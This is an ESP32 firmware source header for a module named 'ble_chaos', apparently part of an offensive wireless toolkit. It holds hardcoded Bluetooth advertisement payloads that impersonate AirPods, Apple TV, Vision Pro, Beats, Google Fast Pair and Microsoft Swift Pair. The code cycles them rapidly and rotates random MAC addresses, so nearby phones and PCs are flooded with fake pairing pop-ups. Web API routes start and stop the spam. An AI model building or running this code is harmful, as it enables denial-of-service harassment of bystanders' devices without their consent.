#pragma once
#include <Arduino.h>
#include <NimBLEDevice.h>
#include "ble_compat.h"  // NimBLE 1.x/2.x shim (C6 builds NimBLE 2.x)
#include "ble_guard.h"   // bleInitSafe — skip BLE when internal RAM is too low
#include "module.h"
#include "safety.h"

// ble_chaos: Rapid-cycle BLE notification spam across Apple, Samsung, Windows payloads
// Rotates through every known popup-trigger advertisement type every few seconds.
// AirPods, Vision Pro, Galaxy Buds, Swift Pair — the full menagerie.
// Prefix: "bc_"

static bool bc_running = false;
static TaskHandle_t bc_task = nullptr;
static uint32_t bc_sent = 0;
static uint32_t bc_errors = 0;
static uint8_t bc_mode = 0;  // 0=all, 1=apple, 2=samsung, 3=windows
static NimBLEAdvertising *bc_adv = nullptr;

static const uint8_t BC_APPLE_AIRPODS[] = {0x4c, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xaa,
                                           0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12};
static const uint8_t BC_APPLE_AIRPODS_PRO[] = {0x4c, 0x00, 0x07, 0x19, 0x07, 0x0e, 0x20, 0x75, 0xaa,
                                               0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12};
static const uint8_t BC_APPLE_AIRPODS_MAX[] = {0x4c, 0x00, 0x07, 0x19, 0x07, 0x0a, 0x20, 0x75, 0xaa,
                                               0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12};
static const uint8_t BC_APPLE_TV[] = {0x4c, 0x00, 0x07, 0x19, 0x07, 0x0f, 0x20, 0x75, 0xaa,
                                      0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12};
static const uint8_t BC_APPLE_VISION[] = {0x4c, 0x00, 0x07, 0x19, 0x07, 0x11, 0x20, 0x75, 0xaa,
                                          0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12};
static const uint8_t BC_APPLE_KEYBOARD[] = {0x4c, 0x00, 0x07, 0x19, 0x07, 0x03, 0x20, 0x75, 0xaa,
                                            0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12};
static const uint8_t BC_APPLE_BEATS[] = {0x4c, 0x00, 0x07, 0x19, 0x07, 0x05, 0x20, 0x75, 0xaa,
                                         0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12};

static const uint8_t BC_FAST_PAIR[] = {0x03, 0x03, 0x2c, 0xfe, 0x16, 0x16, 0x2c,
                                       0xfe, 0x00, 0x00, 0x00, 0x00, 0x00};
static const uint8_t BC_SWIFT_PAIR[] = {0x03, 0x03, 0x53, 0xfe, 0x16, 0x16, 0x53,
                                        0xfe, 0x00, 0x00, 0x00, 0x00, 0x00};

struct BcPayload {
  const uint8_t *data;
  uint8_t len;
  bool is_apple;
};

static const BcPayload BC_PAYLOADS[] = {
    {BC_APPLE_AIRPODS, sizeof(BC_APPLE_AIRPODS), true},
    {BC_APPLE_AIRPODS_PRO, sizeof(BC_APPLE_AIRPODS_PRO), true},
    {BC_APPLE_AIRPODS_MAX, sizeof(BC_APPLE_AIRPODS_MAX), true},
    {BC_APPLE_TV, sizeof(BC_APPLE_TV), true},
    {BC_APPLE_VISION, sizeof(BC_APPLE_VISION), true},
    {BC_APPLE_KEYBOARD, sizeof(BC_APPLE_KEYBOARD), true},
    {BC_APPLE_BEATS, sizeof(BC_APPLE_BEATS), true},
    {BC_FAST_PAIR, sizeof(BC_FAST_PAIR), false},
    {BC_SWIFT_PAIR, sizeof(BC_SWIFT_PAIR), false},
};
#define BC_PAYLOAD_COUNT (sizeof(BC_PAYLOADS) / sizeof(BC_PAYLOADS[0]))

extern "C" int ble_hs_id_set_rnd(const uint8_t *rand_addr);

static void bc_rotate_addr() {
  uint8_t r[6];
  for (int i = 0; i < 6; i++)
    r[i] = esp_random() & 0xFF;
  r[5] |= 0xC0;
  ble_hs_id_set_rnd(r);
}

static void bc_run(void *) {
  if (!bleInitSafe("phantom32-bc")) {  // low internal RAM: end the task instead of aborting
    bc_running = false;
    bc_task = nullptr;
    vTaskDelete(nullptr);
    return;
  }
  NimBLEDevice::setOwnAddrType(1);
  bc_adv = NimBLEDevice::getAdvertising();
  bc_adv->setMinInterval(32);
  bc_adv->setMaxInterval(48);

  uint8_t pkt[31];
  uint8_t idx = 0;

  while (bc_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    const BcPayload &p = BC_PAYLOADS[idx];
    idx = (idx + 1) % BC_PAYLOAD_COUNT;

    // filter by mode
    if (bc_mode == 1 && !p.is_apple)
      continue;
    if (bc_mode == 2 && p.is_apple)
      continue;

    bc_rotate_addr();
    memset(pkt, 0, 31);
    if (p.is_apple) {
      pkt[0] = 0x1e;
      pkt[1] = 0xff;
      memcpy(pkt + 2, p.data, p.len > 29 ? 29 : p.len);
    } else {
      memcpy(pkt, p.data, p.len > 31 ? 31 : p.len);
    }

    NimBLEAdvertisementData advData;
    phBleAddData(advData, pkt, 31);
    bc_adv->setAdvertisementData(advData);
    bc_adv->start();
    vTaskDelay(pdMS_TO_TICKS(100));
    bc_adv->stop();
    bc_sent++;
    vTaskDelay(pdMS_TO_TICKS(50));
  }

  bc_adv->stop();
  bc_task = nullptr;
  vTaskDelete(nullptr);
}

static bool bc_start(const String &q) {
  if (bc_running)
    return false;
  bc_running = true;
  bc_sent = 0;
  bc_errors = 0;
  bc_mode = 0;
  int i;
  if ((i = q.indexOf("mode=")) >= 0) {
    String m = q.substring(i + 5, q.indexOf('&', i) < 0 ? q.length() : q.indexOf('&', i));
    if (m == "apple")
      bc_mode = 1;
    else if (m == "samsung")
      bc_mode = 2;
    else if (m == "windows")
      bc_mode = 3;
  }
  xTaskCreate(bc_run, "ble_chaos", 8192, nullptr, 5, &bc_task);
  return true;
}

static void bc_stop() {
  bc_running = false;
}

static void bc_routes() {
  extern WebServer server;
  server.on("/api/ble chaos/start", HTTP_POST, []() {
    if (!auth_check_post())
      return;
    bool ok = tool_start("ble chaos", "");
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0}");
  });
  server.on("/api/ble chaos/stop", HTTP_POST, []() {
    if (!auth_check_post())
      return;
    tool_stop("ble chaos");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/ble chaos/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    const char *modes[] = {"all", "apple", "samsung", "windows"};
    server.send(200, "application/json",
                "{\"running\":" + String(bc_running ? 1 : 0) + ",\"sent\":" + String(bc_sent) +
                    ",\"mode\":\"" + String(modes[bc_mode]) + "\",\"errors\":" + String(bc_errors) +
                    "}");
  });
}
